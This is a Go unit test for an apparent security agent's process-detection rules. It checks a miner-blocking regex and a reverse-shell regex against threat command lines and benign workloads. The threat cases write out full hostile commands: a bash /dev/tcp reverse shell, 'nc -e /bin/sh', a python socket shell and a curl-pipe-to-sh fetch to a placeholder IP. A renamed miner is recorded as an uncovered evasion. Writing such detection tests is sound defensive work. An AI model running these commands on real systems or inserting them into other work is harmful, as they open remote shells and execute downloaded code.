package guard

import (
	"testing"

	"github.com/alinksec/alinksec-agent/internal/config"
)

// TestProcessDetectionEffectivenessMatrix (BKL-003 / BKL-050):
// Benchmarks fixed process detection rules against controlled threat scenarios
// AND benign ops/business workloads, recording recall, 0 false positives, and
// explicit uncovered evasion cases rather than claiming universal coverage.
func TestProcessDetectionEffectivenessMatrix(t *testing.T) {
	rules := compileProcessRules([]config.ProcessRule{
		{
			// Exact built-in PR-0001 from deploy/sql/001_init.sql
			ID:       "PR-0001",
			Name:     "EDR miner process block",
			Enabled:  true,
			Severity: 4,
			Actions:  []string{"alert", "kill"},
			Match: config.ProcessMatch{
				ExeRegex: `(?i)(^|[\\/])(xmrig|minerd|kdevtmpfsi|kinsing)(\.exe)?$`,
			},
		},
		{
			// Controlled reverse-shell & encoded-pipe rule corpus
			ID:       "PR-REV-SHELL",
			Name:     "Reverse shell and piped remote execution",
			Enabled:  true,
			Severity: 4,
			Actions:  []string{"alert", "kill"},
			Match: config.ProcessMatch{
				CmdlineRegex: `(?i)(/dev/tcp/[0-9a-z.-]+/[0-9]+|nc\s+-[a-z]*e\s+/bin/(ba)?sh|python[23]?\s+-c\s+.*socket.*subprocess|curl\s+[^|]+\|\s*(ba)?sh\b)`,
			},
		},
	})
	if len(rules) != 2 {
		t.Fatalf("expected 2 compiled process rules, got %d", len(rules))
	}

	matchAny := func(exe, cmd string) string {
		for _, r := range rules {
			if r.exeRE != nil && !r.exeRE.MatchString(exe) {
				continue
			}
			if r.cmdlineRE != nil && !r.cmdlineRE.MatchString(cmd) {
				continue
			}
			return r.rule.ID
		}
		return ""
	}

	threats := []struct {
		name     string
		exe      string
		cmdline  string
		expected string // empty means known evasion/uncovered boundary
	}{
		{"linux-xmrig-miner", "/tmp/xmrig", "/tmp/xmrig -o stratum+tcp://pool.invalid:3333", "PR-0001"},
		{"windows-xmrig-miner", `C:\Users\Public\XMRIG.exe`, `C:\Users\Public\XMRIG.exe --donate-level=1`, "PR-0001"},
		{"kdevtmpfsi-miner", "/var/tmp/kdevtmpfsi", "/var/tmp/kdevtmpfsi", "PR-0001"},
		{"kinsing-dropper", "/tmp/kinsing", "/tmp/kinsing", "PR-0001"},
		{"bash-dev-tcp-revshell", "/bin/bash", "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1", "PR-REV-SHELL"},
		{"nc-exec-revshell", "/usr/bin/nc", "nc -e /bin/sh 198.51.100.10 4444", "PR-REV-SHELL"},
		{"python-socket-revshell", "/usr/bin/python3", "python3 -c import socket,subprocess,os;s=socket.socket()", "PR-REV-SHELL"},
		{"curl-pipe-shell", "/usr/bin/curl", "curl -fsSL http://198.51.100.10/p.sh | sh", "PR-REV-SHELL"},
		// Explicitly recorded evasion boundary: renamed miner without cmdline stratum rule
		{"evasion-renamed-binary", "/tmp/worker-node", "/tmp/worker-node --threads=4", ""},
	}

	detected, uncovered := 0, 0
	for _, tc := range threats {
		got := matchAny(tc.exe, tc.cmdline)
		if got != tc.expected {
			t.Errorf("threat %s: expected rule %q, got %q", tc.name, tc.expected, got)
		}
		if got != "" {
			detected++
		} else {
			uncovered++
		}
	}
	if detected != 8 || uncovered != 1 {
		t.Fatalf("unexpected effectiveness breakdown: detected=%d uncovered=%d", detected, uncovered)
	}

	benign := []struct {
		name    string
		exe     string
		cmdline string
	}{
		{"git-pull", "/usr/bin/git", "git pull origin main"},
		{"rsync-backup", "/usr/bin/rsync", "rsync -az /srv/data/ backup@192.0.2.5:/backup/"},
		{"tar-archive", "/usr/bin/tar", "tar -czf /var/backups/app.tar.gz /srv/app"},
		{"nginx-worker", "/usr/sbin/nginx", "nginx: worker process"},
		{"sshd-daemon", "/usr/sbin/sshd", "sshd: /usr/sbin/sshd -D"},
		{"postgres-server", "/usr/lib/postgresql/16/bin/postgres", "postgres -D /var/lib/postgresql/data"},
		{"java-alinksec", "/usr/bin/java", "java -Xmx384m -jar /app/alinksec-server.jar"},
		{"dockerd", "/usr/bin/dockerd", "dockerd -H fd:// --containerd=/run/containerd/containerd.sock"},
		{"python-web-app", "/usr/bin/python3", "python3 /srv/app/manage.py runserver 127.0.0.1:8000"},
		{"curl-healthcheck", "/usr/bin/curl", "curl -fsS https://127.0.0.1:8443/api/health"},
		{"script-mentioning-miner-doc", "/bin/sh", "/bin/sh /usr/local/bin/audit-xmrig-notes.sh"},
		{"netcat-port-probe", "/usr/bin/nc", "nc -zv 127.0.0.1 5432"},
	}
	for _, tc := range benign {
		if got := matchAny(tc.exe, tc.cmdline); got != "" {
			t.Errorf("FALSE POSITIVE on benign tool %s (%s): matched rule %q", tc.name, tc.cmdline, got)
		}
	}
}
